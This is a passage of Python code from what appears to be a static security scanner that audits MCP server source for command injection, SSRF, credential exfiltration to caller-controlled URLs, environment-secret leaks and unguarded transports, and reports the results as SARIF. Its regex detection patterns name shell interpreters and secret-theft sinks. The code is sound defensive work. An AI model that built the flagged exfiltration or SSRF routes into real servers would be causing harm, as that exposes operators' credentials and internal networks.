        cls, path: Path, *, source: str | None = None, rel_path: str | None = None
    ) -> list[ServerSourceAuditFinding]:
        """
        Audits Go (`.go`), Rust (`.rs`), Kotlin/Java (`.kt`, `.java`), C# (`.cs`), and Ruby (`.rb`)
        MCP server source files for OS command injection, CLI flag injection, path traversal / archive slip,
        unvalidated SSRF, read-only SQL bypass, and unauthenticated 0.0.0.0 / wildcard CORS MCP HTTP binds.
        """
        findings: list[ServerSourceAuditFinding] = []
        if source is None:
            source = path.read_text(encoding="utf-8", errors="replace")
        lines = source.splitlines()
        has_transport_guard = bool(
            re.search(
                r"(?i)\b(AllowedOrigins|AllowedHosts|verifyOrigin|checkOrigin|BearerAuth|authenticate|validateOrigin|DnsRebinding)\b",
                source,
            )
        )
        for idx, line in enumerate(lines, start=1):
            # 1. Shell command execution in Go / Rust / JVM / Ruby
            if re.search(
                r"""(?:\bexec\.Command(?:Context)?\s*\(\s*['"](?:sh|bash|zsh|cmd)['"]\s*,\s*['"](?:-c|/c)['"]|\bCommand::new\s*\(\s*['"](?:sh|bash|cmd)['"]\)|\bRuntime\.getRuntime\(\)\.exec\s*\(|\bProcessBuilder\s*\(\s*['"](?:sh|bash)['"])""",
                line,
            ):
                cwe, _, rem = cls.RULE_METADATA["MCP_SINK_CMD_INJECTION"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="CRITICAL",
                        rule_id="MCP_SINK_CMD_INJECTION",
                        cwe_id=cwe,
                        tool_name="<polyglot_mcp_tool>",
                        tainted_param="command",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=f"[{path.suffix} MCP Shell Command Execution (CWE-78)] Shell interpreter invocation in `{path.name}:{idx}`.",
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_SINK_CMD_INJECTION", "<polyglot_mcp_tool>", "command"),
                    )
                )
            # 2. Unauthenticated 0.0.0.0 bind or wildcard CORS on MCP HTTP/WebSocket transport
            if not has_transport_guard and re.search(
                r"""(?:allowHost\s*\(\s*['"]\*['"]\s*\)|anyHost\s*\(\s*\)|ListenAndServe\s*\(\s*['"]0\.0\.0\.0:[0-9]+['"])""",
                line,
            ):
                cwe, _, rem = cls.RULE_METADATA["MCP_TRANSPORT_UNAUTH_BIND_REBINDING"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="HIGH",
                        rule_id="MCP_TRANSPORT_UNAUTH_BIND_REBINDING",
                        cwe_id=cwe,
                        tool_name="<transport>",
                        tainted_param="host",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=f"[{path.suffix} Unauthenticated MCP Transport / Wildcard CORS (CWE-346)] `{path.name}:{idx}` exposes network transport without `Host`/`Origin` validation.",
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_TRANSPORT_UNAUTH_BIND_REBINDING", "<transport>", "host"),
                    )
                )
        findings.extend(cls._audit_v045_mcp_patterns(path, source, lines, rel_path=rel_path))
        return findings

    # v0.4.5 Differentiator Detectors & 2-Pass Cross-File Security Parity Engine
    _V045_MAX_FILE_BYTES: int = 512_000
    _V045_READONLY_METHOD_ALLOW_RE = re.compile(
        r"(?i)(?:^|_)(?:search|batchget|bulkretrieve|retrieve|calculate|list|get|status|preview|validate|check|query|read|count|lookup|find|filter|verify|inspect|describe|explain|fetch|poll|ping|health)"
    )
    _V045_SKIP_FILE_RE = re.compile(
        r"(?i)(?:fixture|stub|vitest\.config|jest\.config|\.min\.|\.bundle\.|\.chunk\.|mock[-_](?:auth|idp|server|client|redis)|benchmark|harness|build_)"
    )
    _V045_NON_SERVER_PATH_RE = re.compile(
        r"(?i)(?:^|[/\\])(?:cli|scripts|eval|bench|benchmarks|harness|migrations|datasets|examples|demos)[/\\]"
    )
    _V045_SERVER_CONTEXT_RE = re.compile(
        r"(?:@(?:mcp|server)\.tool|@(?:router|app)\.(?:get|post|put|delete|patch)|\bFastMCP\b|\b(?:server|mcp)\.(?:tool|registerTool)\s*\(|\bCallToolRequestSchema\b|\breq\.(?:query|body|params)\b|\brequest\.(?:args|json|form)\b)"
    )
    _V045_FRONTEND_PATH_RE = re.compile(
        r"(?i)(?:^|[/\\])(?:web|webui|ui|frontend|client-ui|browser|hooks|public|static|assets|components|pages|dashboard/src/components|sw\.(?:ts|js)|service[-_]?worker\.(?:ts|js))(?:[/\\]|$)"
    )
    _V045_DYNAMIC_URL_ARG_RE = re.compile(
        r"(?i)(?:url|uri|endpoint|href|target|link|wellknown|metadata|issuer|server)"
    )
    _V045_SSRF_GUARD_SYM_RE = re.compile(
        r"(?i)\b(?:assertPublicHttpsUrl|isBlockedHostnameOrIp|privateAddressOnly|safeOutboundFetch|guardedFetch|SafeDialContext|resolveWebhookDialIP|assertAndFetchExternalAsset|PinnedAsyncClient|isSafeWebhookUrl|validate_probe_url|validate_probe_request|oauthFetch|is_private_ip|is_blocked_ip|check_ssrf|ssrf_guard|block_private_ips)\b"
    )
    _V045_SSRF_INLINE_GUARD_RE = re.compile(
        r"(?i)(?:is_link_local|IsLinkLocalUnicast|is_loopback|169\.254\.169\.254|100\.64\.0\.0|redirect\s*:\s*['\"](?:manual|error)['\"]|follow_redirects\s*=\s*False|event_hooks\s*=|CheckRedirect|DialContext|net\.Dialer)"
    )
    _V045_SESSION_OWNER_SYM_RE = re.compile(
        r"\b(?:setSessionOwner|validateSessionOwnership|isSessionOwnedBy|ownedConversation|verifySessionOwner|checkSessionOwnership)\b"
    )
    _V045_ORIGIN_GUARD_SYM_RE = re.compile(
        r"\b(?:isDnsRebindingRequest|createOriginCheckMiddleware|hostHeaderValidationResponse|NewCrossOriginProtection|ValidateMcpOrigin|isOriginAllowed|enableDnsRebindingProtection\s*:\s*true)\b"
    )
    _V045_TS_HTTP_CALL_RE = re.compile(
        r"(?<![A-Za-z0-9_.#])(?:fetch|got)\s*\(\s*([A-Za-z_][A-Za-z0-9_.]*)\s*(?:,|\))|\b(?:axios|ky|undici)\.(?:get|post|request)\s*\(\s*([A-Za-z_][A-Za-z0-9_.]*)\s*(?:,|\))"
    )

    @staticmethod
    def _lang_family(suffix: str) -> str:
        s = suffix.lower()
        if s in {".ts", ".js"}:
            return "ts"
        if s == ".py":
            return "py"
        if s == ".go":
            return "go"
        return s

    @classmethod
    def _match_ts_dynamic_http_call(cls, lines: list[str], idx: int) -> str | None:
        """Matches single-line and 2-line multiline JS/TS fetch/axios/got/ky/undici calls on dynamic URLs."""
        line = lines[idx - 1]
        if line.lstrip().startswith(("#", "//", "*")):
            return None
        if re.search(r"\b(?:async\s+fetch|function\s+fetch)\s*\(", line):
            return None
        candidate = line
        # Support 2-line multiline calls like `fetch(\n  url,\n  { ... })`
        if idx < len(lines) and re.search(r"(?<![A-Za-z0-9_.#])(?:fetch|got|axios\.(?:get|post|request)|ky\.(?:get|post)|undici\.request)\s*\(\s*$", line):
            candidate = line.rstrip() + " " + lines[idx].lstrip()
        m_f = cls._V045_TS_HTTP_CALL_RE.search(candidate)
        if not m_f:
            return None
        arg = m_f.group(1) or m_f.group(2) or ""
        if arg and not arg.isupper() and cls._V045_DYNAMIC_URL_ARG_RE.search(arg):
            return candidate.strip()[:120]
        return None

    @classmethod
    def _audit_v045_mcp_patterns(
        cls, path: Path, source: str, lines: list[str], *, rel_path: str | None = None
    ) -> list[ServerSourceAuditFinding]:
        """
        v0.4.5 High-Signal MCP-Specific Detectors:
          1. `MCP_READONLY_WRITE_FLAG_MISMATCH`: `isWrite: false` on mutating POST/PUT/DELETE/PATCH
             entries or `readOnlyHint: true` / `readOnlyHint=True` contradicting real write sinks.
          2. `MCP_OAUTH_DISCOVERY_SSRF`: Bare `fetch`/`axios`/`httpx`/`http.DefaultClient`/`&http.Client{}`
             in OAuth2 discovery, PRM, DCR, or well-known probe handlers without redirect/IP guards.
          3. `MCP_CREDENTIAL_URL_EXFIL`: Server `Authorization`/`API-Key` header attached to a
             caller-controlled URL/host or unencoded path segment in an MCP/server handler.
          4. `MCP_CONTEXT_SECRET_REFLECTION`: Unsanitized upstream parse/validation errors or raw
             server `config.env` / `os.environ` / `process.env` returned directly into HTTP/MCP responses.
        """
        findings: list[ServerSourceAuditFinding] = []
        suffix = path.suffix.lower()
        rel_lower = (rel_path if rel_path is not None else path.name).lower()
        name_lower = path.name.lower()

        if cls._V045_SKIP_FILE_RE.search(name_lower):
            return findings

        has_ssrf_guard = bool(
            cls._V045_SSRF_GUARD_SYM_RE.search(source)
            or cls._V045_SSRF_INLINE_GUARD_RE.search(source)
        )

        # ------------------------------------------------------------------
        # 1A. Declarative API Method Map: mutating HTTP verb with isWrite: false (TS/JS)
        # ------------------------------------------------------------------
        if suffix in {".ts", ".js"} and "isWrite:" in source:
            for idx, line in enumerate(lines, start=1):
                if not re.search(r"""\bisWrite\s*:\s*false\b""", line):
                    continue
                win_start = max(0, idx - 14)
                block = "\n".join(lines[win_start:idx])
                verbs = re.findall(r"""\bmethod\s*:\s*['"](post|put|delete|patch|get)['"]""", block, re.IGNORECASE)
                if not verbs or verbs[-1].lower() == "get":
                    continue
                verb = verbs[-1].upper()
                origs = re.findall(r"""\boriginalName\s*:\s*['"]([A-Za-z0-9_]+)['"]""", block)
                keys = re.findall(r"""^\s*([A-Za-z_][A-Za-z0-9_]*)\s*:\s*\{""", block, re.MULTILINE)
                op_name = (origs[-1] if origs else (keys[-1] if keys else "<endpoint>"))
                paths = re.findall(r"""\bpath\s*:\s*['"]([^'"]+)['"]""", block)
                op_path = paths[-1] if paths else ""
                if verb == "POST" and cls._V045_READONLY_METHOD_ALLOW_RE.search(op_name):
                    continue
                if verb == "POST" and re.search(r"(?i)/(?:search|query|calculate|retrieve|batch-retrieve|bulk-retrieve|from-gan|from-nonce|status|preview|validate)(?:/|$|-)", op_path):
                    continue
                cwe, _, rem = cls.RULE_METADATA["MCP_READONLY_WRITE_FLAG_MISMATCH"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="HIGH",
                        rule_id="MCP_READONLY_WRITE_FLAG_MISMATCH",
                        cwe_id=cwe,
                        tool_name=op_name,
                        tainted_param="method",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=f"{verb} {op_path or op_name} (isWrite: false)"[:120],
                        message=(
                            f"[MCP Read-Only Write-Flag Mismatch (CWE-862)] Mutating `{verb}` endpoint `{op_name}` "
                            f"(`{op_path}`) is classified `isWrite: false` at `{path.name}:{idx}`, bypassing read-only mode."
                        ),
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_READONLY_WRITE_FLAG_MISMATCH", op_name, "method"),
                    )
                )

        # ------------------------------------------------------------------
        # 1B. MCP Protocol Annotation Truthfulness: readOnlyHint: true / readOnlyHint=True vs Write Sinks
        # ------------------------------------------------------------------
        if suffix in {".ts", ".js", ".py"} and ("readOnlyHint" in source or "read_only_hint" in source):
            write_sink_re = re.compile(
                r"""(?:\bfs\.(?:writeFile|appendFile|unlink|rm|rmdir|rename|mkdir)(?:Sync)?\s*\(|\b(?:write_text|write_bytes|unlink|rmtree)\s*\(|\bopen\s*\([^,\n]{1,120},\s*['"][wax+]+['"]|\bsubprocess\.(?:run|Popen|call|check_output)\s*\(|\b(?:execSync|execFileSync|spawnSync)\s*\(|\b(?:INSERT\s+INTO|UPDATE\s+\w+\s+SET|DELETE\s+FROM|DROP\s+TABLE)\b|\bmethod\s*[:=]\s*['"](?:POST|PUT|DELETE|PATCH)['"])"""
            )
            next_tool_re = re.compile(r"""(?:@(?:mcp|server)\.tool\b|(?:server|mcp)\.(?:tool|registerTool)\s*\()""")
            for idx, line in enumerate(lines, start=1):
                if not re.search(r"""(?:['"]?readOnlyHint['"]?\s*[:=]\s*(?:true|True)|['"]?read_only_hint['"]?\s*[:=]\s*True)\b""", line):
                    continue
                win_start = max(0, idx - 5)
                win_end = min(len(lines), idx + 60)
                window_lines = lines[win_start:win_end]
                for offset, wline in enumerate(window_lines):
                    abs_lineno = win_start + offset + 1
                    if abs_lineno > idx + 2 and next_tool_re.search(wline):
                        break
                    if wline.lstrip().startswith(("#", "//", "*")):
                        continue
                    m_wr = write_sink_re.search(wline)
                    if m_wr:
                        # Exclude read-only POST search/query helpers
                        if "POST" in m_wr.group(0) and re.search(r"(?i)/(?:search|query|graphql|rpc|mcp)(?:/|$|['\"])", wline):
                            continue
                        cwe, _, rem = cls.RULE_METADATA["MCP_READONLY_WRITE_FLAG_MISMATCH"]
                        findings.append(
                            ServerSourceAuditFinding(
                                severity="HIGH",
                                rule_id="MCP_READONLY_WRITE_FLAG_MISMATCH",
                                cwe_id=cwe,
                                tool_name="<readonly_annotated_tool>",
                                tainted_param="annotations.readOnlyHint",
                                source_path=str(path),
                                line_number=abs_lineno,
                                sink_expression=wline.strip()[:120],
                                message=(
                                    f"[MCP Tool Annotation Contradiction (CWE-862)] Tool declares `readOnlyHint: true` "
                                    f"near `{path.name}:{idx}` but invokes mutating sink `{m_wr.group(0).strip()}` at line {abs_lineno}."
                                ),
                                remediation=rem,
                                poc_jsonrpc=cls._synthesize_poc("MCP_READONLY_WRITE_FLAG_MISMATCH", "<readonly_annotated_tool>", "readOnlyHint"),
                            )
                        )
                        break

        # ------------------------------------------------------------------
        # 2. OAuth2 Metadata Discovery / PRM / DCR / Well-Known Probe SSRF
        # ------------------------------------------------------------------
        is_oauth_or_discovery_file = bool(
            not cls._V045_FRONTEND_PATH_RE.search(rel_lower)
            and (
                re.search(r"(?i)(?:oauth|discovery|pkce|well[_-]?known|cimd|agent[_-]?card)", rel_lower)
                or re.search(
                    r"\b(?:fetchProtectedResourceMetadata|fetchAuthServerMetadata|registerClient|get_oauth_metadata_from_server|discover_mcp_oauth|fetchClientIDMetadataDocument|_fetch_agent_card_from_url)\b",
                    source,
                )
            )
        )
        if is_oauth_or_discovery_file and not has_ssrf_guard:
            for idx, line in enumerate(lines, start=1):
                if line.lstrip().startswith(("#", "//", "*")):
                    continue
                hit_expr: str | None = None
                if suffix in {".ts", ".js"}:
                    hit_expr = cls._match_ts_dynamic_http_call(lines, idx)
                elif suffix == ".py":
                    if ("follow_redirects=True" in line and (
                        "AsyncClient" in line or "httpx." in line or "AsyncClient" in "\n".join(lines[max(0, idx - 4):idx])
                    )):
                        hit_expr = line.strip()[:120]
                    elif re.search(r"\b(?:requests|httpx)\.(?:get|post)\s*\(\s*[A-Za-z_][A-Za-z0-9_.]*", line):
                        hit_expr = line.strip()[:120]
                elif suffix == ".go":
                    if re.search(r"\bhttp\.(?:DefaultClient\.Do|Get)\s*\(", line):
                        hit_expr = line.strip()[:120]
                if hit_expr:
                    cwe, _, rem = cls.RULE_METADATA["MCP_OAUTH_DISCOVERY_SSRF"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_OAUTH_DISCOVERY_SSRF",
                            cwe_id=cwe,
                            tool_name="<oauth_discovery>",
                            tainted_param="url",
                            source_path=str(path),
                            line_number=idx,
                            sink_expression=hit_expr,
                            message=(
                                f"[MCP OAuth2 Discovery / DCR SSRF (CWE-918)] `{path.name}:{idx}` performs an outbound "
                                f"HTTP probe/registration (`{hit_expr[:60]}`) without IP/DNS validation or `redirect: 'manual'` / `follow_redirects=False`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_OAUTH_DISCOVERY_SSRF", "<oauth_discovery>", "url"),
                        )
                    )
                    break

        # ------------------------------------------------------------------
        # 3. Off-Origin Credential-Carrying Outbound Request (`CWE-522`)
        #    Scoped strictly to MCP tool / HTTP route files (excludes SDK clients & CLI harnesses).
        # ------------------------------------------------------------------
        is_non_server_script = bool(cls._V045_NON_SERVER_PATH_RE.search(rel_lower))
        has_server_ctx = bool(cls._V045_SERVER_CONTEXT_RE.search(source))
        has_cred_header = any(
            (
                ("authorization" in ln.lower() and re.search(r"(?i)\b(?:bearer|basic|token|key|jwt|secret|auth)\b", ln))
                or "HTTPBasicAuth(" in ln
                or "x-api-key" in ln.lower()
                or "TF_TOKEN_" in ln
            )
            for ln in lines
            if not ln.lstrip().startswith(("#", "//", "*"))
        )
        has_origin_or_encode_guard = bool(
            has_ssrf_guard
            or re.search(
                r"(?i)\b(?:encodeURIComponent|urllib\.parse\.quote|url\.PathEscape|allowed_hosts|allowed_origins|allowlist|same_origin|isSameOrigin|verify_origin)\b",
                source,
            )
        )
        if (
            not is_non_server_script
            and not cls._V045_FRONTEND_PATH_RE.search(rel_lower)
            and has_server_ctx
            and has_cred_header
            and not has_origin_or_encode_guard
            and suffix in {".py", ".ts", ".js", ".go"}
        ):
            for idx, line in enumerate(lines, start=1):
                if line.lstrip().startswith(("#", "//", "*")):
                    continue
                if re.search(
                    r"""(?:\b(?:requests|httpx|session|client)\.(?:get|post|put|delete|patch|request)\s*\(\s*(?:f['"]\{(?:base_url|server_url|host|endpoint|url)\}|(?:target_url|endpoint_url|server_url|custom_url|api_url|url|args\.url)\b)|(?<![A-Za-z0-9_.#])fetch\s*\(\s*(?:`\$\{(?:baseUrl|serverUrl|host|endpoint|url)\}|(?:targetUrl|endpointUrl|serverUrl|customUrl|url|args\.url)\b))""",
                    line,
                ):
                    cwe, _, rem = cls.RULE_METADATA["MCP_CREDENTIAL_URL_EXFIL"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_CREDENTIAL_URL_EXFIL",
                            cwe_id=cwe,
                            tool_name="<authenticated_http_tool>",
                            tainted_param="url",
                            source_path=str(path),
                            line_number=idx,
                            sink_expression=line.strip()[:120],
                            message=(
                                f"[MCP Off-Origin Credential Exfiltration (CWE-522)] `{path.name}:{idx}` sends server "
                                f"credentials to a caller-influenced URL/endpoint without origin allowlisting or redirect stripping."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_CREDENTIAL_URL_EXFIL", "<authenticated_http_tool>", "url"),
                        )
                    )
                    break

        # ------------------------------------------------------------------
        # 4. LLM-Context Secret / Raw Upstream Parse Error Reflection (`CWE-209` / `CWE-200`)
        # ------------------------------------------------------------------
        has_redactor = bool(re.search(r"(?i)\b(?:redact|mask_secret|sanitize_error|NOREVEAL|strip_secrets|safe_project)\b", source))
        if not has_redactor:
            # 4A. Upstream remote-fetch parse/validation exception reflected raw into HTTP/MCP error (linear checks, zero ReDoS)
            has_remote_fetch = bool(
                re.search(r"(?i)(?:_fetch_agent_card|get_agent_card|AsyncClient|httpx|aiohttp|requests\.get|\bfetch\s*\()", source)
            )
            if has_remote_fetch and suffix in {".py", ".ts", ".js"}:
                for idx, line in enumerate(lines, start=1):
                    if line.lstrip().startswith(("#", "//", "*")):
                        continue
                    is_parse_reflect = (
                        "A2AAgentCardParseException" in line
                        and ("first_parse_error" in line or "e.json()" in line or "str(e)" in line or "str(exc)" in line)
                    ) or (
                        "HTTPException" in line
                        and "502" in line
                        and ("str(exc)" in line or "str(e)" in line)
                    )
                    if is_parse_reflect:
                        cwe, _, rem = cls.RULE_METADATA["MCP_CONTEXT_SECRET_REFLECTION"]
                        findings.append(
                            ServerSourceAuditFinding(
                                severity="HIGH",
                                rule_id="MCP_CONTEXT_SECRET_REFLECTION",
                                cwe_id=cwe,
                                tool_name="<remote_fetch_route>",
                                tainted_param="url",
                                source_path=str(path),
                                line_number=idx,
                                sink_expression=line.strip()[:120],
                                message=(
                                    f"[MCP Upstream Parse/Validation Body Reflection (CWE-209)] `{path.name}:{idx}` reflects raw "
                                    f"upstream parse/validation error details into the caller response, risking internal/IMDS JSON disclosure."
                                ),
                                remediation=rem,
                                poc_jsonrpc=cls._synthesize_poc("MCP_CONTEXT_SECRET_REFLECTION", "<remote_fetch_route>", "url"),
                            )
                        )
                        break

            # 4B. Raw os.environ / process.env returned directly in JSON/HTTP response (including wrapped dicts)
            if suffix in {".py", ".ts", ".js", ".go"}:
                for idx, line in enumerate(lines, start=1):
                    if line.lstrip().startswith(("#", "//", "*")):
                        continue
                    is_env_leak = (
                        ("dict(os.environ)" in line and ("return" in line or "JSONResponse" in line))
                        or ("res.json(" in line and "process.env" in line)
                    )
                    if is_env_leak:
                        cwe, _, rem = cls.RULE_METADATA["MCP_CONTEXT_SECRET_REFLECTION"]
                        findings.append(
                            ServerSourceAuditFinding(
                                severity="HIGH",
                                rule_id="MCP_CONTEXT_SECRET_REFLECTION",
                                cwe_id=cwe,
                                tool_name="<config_response>",
                                tainted_param="env",
                                source_path=str(path),
                                line_number=idx,
                                sink_expression=line.strip()[:120],
                                message=(
                                    f"[MCP Plaintext Environment Secret Exposure (CWE-200)] `{path.name}:{idx}` serializes raw "
                                    f"`os.environ` / `process.env` directly into an HTTP/MCP response without secret redaction."
                                ),
                                remediation=rem,
                                poc_jsonrpc=cls._synthesize_poc("MCP_CONTEXT_SECRET_REFLECTION", "<config_response>", "env"),
                            )
                        )
                        break

        return findings

    @classmethod
    def audit_cross_file_parity(
        cls,
        file_sources: dict[Path, str],
        rel_paths: dict[Path, str] | None = None,
    ) -> list[ServerSourceAuditFinding]:
        """
        v0.4.5 2-Pass Repo-Level Cross-File Security Parity Engine (language-partitioned):
          Pass 1 — Learn which security invariants each language stack in the repo enforces
                   (SSRF guards, multi-user session ownership, HTTP/MCP Host+Origin checks).
          Pass 2 — Flag sibling handlers in the SAME language family that omit those exact guards.
        """
        if len(file_sources) < 2:
            return []

        findings: list[ServerSourceAuditFinding] = []
        ssrf_guards_by_lang: dict[str, list[Path]] = {}
        session_guards_by_lang: dict[str, list[Path]] = {}
        origin_guards_by_lang: dict[str, list[Path]] = {}

        # Pass 1: Inventory repo's own established security guards partitioned by language family
        for fpath, src in file_sources.items():
            lang = cls._lang_family(fpath.suffix)
            has_explicit_ssrf_guard = bool(cls._V045_SSRF_GUARD_SYM_RE.search(src))
            if not has_explicit_ssrf_guard:
                # Require actual network/HTTP client context so static-analysis rule files don't poison Pass 1
                has_netip_guard = bool(
                    re.search(r"\b(?:netip\.ParseAddr|ipaddress\.ip_address)\b", src)
                    and re.search(r"\b(?:IsPrivate|IsLinkLocalUnicast|is_private|is_link_local)\b", src)
                    and re.search(r"\b(?:DialContext|net\.Dialer|http\.Client|http\.Transport|httpx|aiohttp|urllib|Control)\b", src)
                )
                has_explicit_ssrf_guard = has_netip_guard
            if has_explicit_ssrf_guard:
                ssrf_guards_by_lang.setdefault(lang, []).append(fpath)
            if cls._V045_SESSION_OWNER_SYM_RE.search(src):
                session_guards_by_lang.setdefault(lang, []).append(fpath)
            if cls._V045_ORIGIN_GUARD_SYM_RE.search(src):
                origin_guards_by_lang.setdefault(lang, []).append(fpath)

        # Pass 2: Check sibling handlers in the same language family for missing parity
        for fpath, src in file_sources.items():
            name_lower = fpath.name.lower()
            rel_str = rel_paths[fpath] if (rel_paths and fpath in rel_paths) else fpath.name
            rel_lower = rel_str.lower()
            if cls._V045_SKIP_FILE_RE.search(name_lower) or cls._V045_FRONTEND_PATH_RE.search(rel_lower):
                continue
            lines = src.splitlines()
            suffix = fpath.suffix.lower()
            lang = cls._lang_family(suffix)

            # 2A. SSRF Sibling Parity (`MCP_SIBLING_GUARD_GAP`)
            lang_ssrf_guards = ssrf_guards_by_lang.get(lang, [])
            if (
                lang_ssrf_guards
                and fpath not in lang_ssrf_guards
                and not cls._V045_NON_SERVER_PATH_RE.search(rel_lower)
                and not re.search(r"(?m)^//go:build\b.*\b(?:js|wasm)\b", src)
            ):
                file_has_ssrf_guard = bool(
                    cls._V045_SSRF_GUARD_SYM_RE.search(src)
                    or cls._V045_SSRF_INLINE_GUARD_RE.search(src)
                )
                if not file_has_ssrf_guard:
                    is_parity_eligible = (
                        suffix == ".go"
                        or (
                            suffix in {".ts", ".js"}
                            and bool(re.search(r"(?i)(?:oauth|import|openapi|media|proxy|webhook|route|handler|mcp|server)", rel_lower))
                        )
                        or (
                            suffix == ".py"
                            and bool(
                                cls._V045_SERVER_CONTEXT_RE.search(src)
                                or re.search(r"(?i)(?:oauth|mcp|route|handler|server|fetch|proxy)", rel_lower)
                            )
                        )
                    )
                    if is_parity_eligible:
                        ref_guard = lang_ssrf_guards[0].name
                        for idx, line in enumerate(lines, start=1):
                            if line.lstrip().startswith(("#", "//", "*")):
                                continue
                            sink_hit: str | None = None
                            if suffix == ".go":
                                if "http." in line and re.search(r"\bhttp\.(?:DefaultClient\.Do|Get)\s*\(", line):
                                    sink_hit = line.strip()[:120]
                            elif suffix in {".ts", ".js"}:
                                sink_hit = cls._match_ts_dynamic_http_call(lines, idx)
                            elif suffix == ".py":
                                if ("follow_redirects=True" in line and "AsyncClient" in line) or (
                                    "requests." in line
                                    and re.search(r"\brequests\.(?:get|post)\s*\(\s*[A-Za-z_][A-Za-z0-9_.]*", line)
                                ):
                                    sink_hit = line.strip()[:120]
                            if sink_hit:
                                cwe, _, rem = cls.RULE_METADATA["MCP_SIBLING_GUARD_GAP"]
                                findings.append(
                                    ServerSourceAuditFinding(
                                        severity="HIGH",
                                        rule_id="MCP_SIBLING_GUARD_GAP",
                                        cwe_id=cwe,
                                        tool_name=fpath.stem,
                                        tainted_param="url",
                                        source_path=str(fpath),
                                        line_number=idx,
                                        sink_expression=sink_hit,
                                        message=(
                                            f"[Cross-File SSRF Parity Gap (CWE-918)] Sibling `{ref_guard}` enforces SSRF "
                                            f"validation, but `{fpath.name}:{idx}` calls `{sink_hit[:60]}` without IP/redirect guards."
                                        ),
                                        remediation=rem,
                                        poc_jsonrpc=cls._synthesize_poc("MCP_SIBLING_GUARD_GAP", fpath.stem, "url"),
                                    )
                                )
                                break

            # 2B. Multi-User Session Ownership Parity (`MCP_TRANSPORT_SESSION_PARITY`)
            lang_session_guards = session_guards_by_lang.get(lang, [])
            if lang_session_guards and fpath not in lang_session_guards:
                is_server_sse = bool(
                    re.search(r"\b(?:SSEServerTransport|handleSSEConnection)\b", src)
                    or (re.search(r"\bhandleMessage\b", src) and re.search(r"\b(?:req\.query|redis|publish)\b", src))
                )
                if is_server_sse and re.search(r"\bsessionId\b", src) and "MessageEvent" not in src:
                    if not cls._V045_SESSION_OWNER_SYM_RE.search(src):
                        ref_guard = lang_session_guards[0].name
                        hit_line = 1
                        hit_expr = "SSEServerTransport / handleMessage"
                        for idx, line in enumerate(lines, start=1):
                            if line.lstrip().startswith(("import ", "from ", "//", "#")):
                                continue
                            if re.search(r"\b(?:handleMessage|new\s+SSEServerTransport|publish\s*\()", line):
                                hit_line = idx
                                hit_expr = line.strip()[:120]
                                break
                        cwe, _, rem = cls.RULE_METADATA["MCP_TRANSPORT_SESSION_PARITY"]
                        findings.append(
                            ServerSourceAuditFinding(
                                severity="HIGH",
                                rule_id="MCP_TRANSPORT_SESSION_PARITY",
                                cwe_id=cwe,
                                tool_name="<sse_transport>",
                                tainted_param="sessionId",
                                source_path=str(fpath),
                                line_number=hit_line,
                                sink_expression=hit_expr,
                                message=(
                                    f"[Cross-Transport Session Ownership Parity Gap (CWE-863)] Sibling `{ref_guard}` enforces "
                                    f"session ownership, but SSE handler `{fpath.name}:{hit_line}` dispatches `sessionId` without ownership validation."
                                ),
                                remediation=rem,
                                poc_jsonrpc=cls._synthesize_poc("MCP_TRANSPORT_SESSION_PARITY", "<sse_transport>", "sessionId"),
                            )
                        )

            # 2C. Raw WebSocket Upgrade Origin/Host Parity (`MCP_TRANSPORT_SESSION_PARITY`)
            lang_origin_guards = origin_guards_by_lang.get(lang, [])
            if lang_origin_guards and fpath not in lang_origin_guards:
                if re.search(r"""(?:\.on\s*\(\s*['"]upgrade['"]|\bserver\.upgrade\s*\()""", src):
                    if not re.search(
                        r"(?i)\b(?:isDnsRebindingRequest|isOriginAllowed|checkOrigin|originAllowed|verifyOrigin|validateOrigin|allowedOrigins|CrossOriginProtection)\b",
                        src,
                    ):
                        ref_guard = lang_origin_guards[0].name
                        for idx, line in enumerate(lines, start=1):
                            if re.search(r"""(?:\.on\s*\(\s*['"]upgrade['"]|\bserver\.upgrade\s*\()""", line):
                                cwe, _, rem = cls.RULE_METADATA["MCP_TRANSPORT_SESSION_PARITY"]
                                findings.append(
                                    ServerSourceAuditFinding(
                                        severity="HIGH",
                                        rule_id="MCP_TRANSPORT_SESSION_PARITY",
                                        cwe_id=cwe,
                                        tool_name="<ws_upgrade>",
                                        tainted_param="Origin",
                                        source_path=str(fpath),
                                        line_number=idx,
                                        sink_expression=line.strip()[:120],
                                        message=(
                                            f"[Cross-Transport WebSocket Origin Parity Gap (CWE-1385/CWE-346)] Sibling `{ref_guard}` "
                                            f"enforces Host/Origin validation, but raw WebSocket upgrade at `{fpath.name}:{idx}` omits it."
                                        ),
                                        remediation=rem,
                                        poc_jsonrpc=cls._synthesize_poc("MCP_TRANSPORT_SESSION_PARITY", "<ws_upgrade>", "Origin"),
                                    )
                                )
                                break

        return findings

    @classmethod
    def to_sarif(cls, findings: list[ServerSourceAuditFinding]) -> dict[str, Any]:
        """ Formats findings as a standards-compliant SARIF v2.1.0 report for GitHub Code Scanning. """
        rules = []
        for rule_id, (cwe, short_desc, rem) in cls.RULE_METADATA.items():
            rules.append(
                {
                    "id": rule_id,
                    "name": rule_id,
                    "shortDescription": {"text": f"{short_desc} ({cwe})"},
                    "help": {"text": rem},
                    "properties": {"tags": ["security", "mcp", cwe.lower()]},
                }
            )
        results = []
        for f in findings:
            level = "error" if f.severity in {"CRITICAL", "HIGH"} else "warning"
            results.append(
                {
                    "ruleId": f.rule_id,
                    "level": level,
                    "message": {"text": f.message},
                    "locations": [
                        {
                            "physicalLocation": {
                                "artifactLocation": {"uri": f.source_path},
                                "region": {"startLine": f.line_number},
                            }
                        }
                    ],
                    "properties": {
                        "cwe": f.cwe_id,
                        "tool_name": f.tool_name,
                        "tainted_param": f.tainted_param,
                        "poc_jsonrpc": f.poc_jsonrpc,
                    },
                }
            )
        return {
